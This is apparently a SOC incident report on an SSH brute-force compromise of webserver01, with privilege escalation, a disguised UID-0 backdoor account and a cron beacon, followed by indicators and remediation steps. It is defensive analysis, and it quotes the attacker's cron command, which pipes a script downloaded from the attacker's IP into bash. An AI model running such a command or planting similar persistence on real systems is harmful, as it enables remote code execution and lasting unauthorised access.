# Incident Report — SSH Brute Force & Privilege Escalation

**Incident Classification:** True Positive

**Case Report:**
Between 02:14:01–02:14:37 UTC on 2026-08-10, source IP `185.220.101.47` conducted an SSH brute-force attack against `webserver01`, attempting logins against multiple usernames (admin, root, administrator, backup, svc-backup) — 11 failed attempts in total. The attacker successfully authenticated to the `svc-backup` account at 02:14:44. Immediately after gaining access, the attacker abused `svc-backup`'s sudo privileges to spawn an interactive root shell via `sudo /bin/bash` at 02:15:02.

With root access, the attacker created a new local account, `sysupdate`, with UID 0 — effectively a second root account disguised under an innocuous name — and set a password on it to ensure standing access. A cron job was then installed under this account to establish command-and-control persistence: every 30 minutes, the host beacons out to `185.220.101.47:8080` and pipes the downloaded script directly into `bash` (`curl -s http://185.220.101.47:8080/update.sh | bash`), a fileless execution technique that avoids writing the payload to disk. This beacon was confirmed active at 02:41, 03:11, and 03:41.

A second, apparently unrelated brute-force attempt against the `admin` account from `91.203.5.12` occurred at 06:02 but failed (2 attempts, no compromise). A later login by the `deploy` account at 09:15, using publickey authentication from an internal IP (`10.0.0.15`), was assessed as likely legitimate based on auth method, source, and lack of any prior failed attempts, though this should be confirmed against historical baseline behavior for full certainty.

**Time of Activity:** 2026-08-10, 02:14:01 UTC – 03:41:00 UTC (initial brute force through last confirmed beacon)

**List of Affected Entities:**
- Host: `webserver01`
- Compromised account: `svc-backup`
- Attacker-created account: `sysupdate` (UID 0)
- Root account (via privilege escalation)

**Reason for Classifying as True Positive:**
Confirmed successful unauthorized authentication following a brute-force attack, confirmed privilege escalation to root via sudo, confirmed creation of an unauthorized UID-0 backdoor account, and confirmed ongoing outbound beaconing to an external attacker-controlled IP executing remotely-served code on a recurring schedule.

**Reason for Escalating the Alert:**
Full root-level compromise of the host with an active, persistent command-and-control channel still beaconing at time of detection. The attacker has standing backdoor access (`sysupdate`) independent of the original compromised account, meaning containment of `svc-backup` alone would not fully evict the attacker.

**Recommended Remediation Actions:**
- Immediately disable the `svc-backup` and `sysupdate` accounts
- Block `185.220.101.47` at the firewall
- Remove the malicious cron job from root's/`sysupdate`'s crontab
- Force credential rotation on `svc-backup`; investigate why this service account had sudo rights to an interactive shell and remove that access if unnecessary
- Audit the host (and other hosts in the fleet) for additional UID-0 accounts that shouldn't exist
- Implement SSH hardening: rate limiting/fail2ban or move to key-only authentication to prevent future brute-force success
- Confirm `deploy`'s login against historical baseline before fully closing that item

**List of Attack Indicators (IOCs):**
- Source IP: `185.220.101.47`
- Beacon destination: `185.220.101.47:8080`
- Beacon payload path: `/update.sh`
- Compromised account: `svc-backup`
- Backdoor account: `sysupdate` (UID 0)
- Cron beacon interval: every 30 minutes
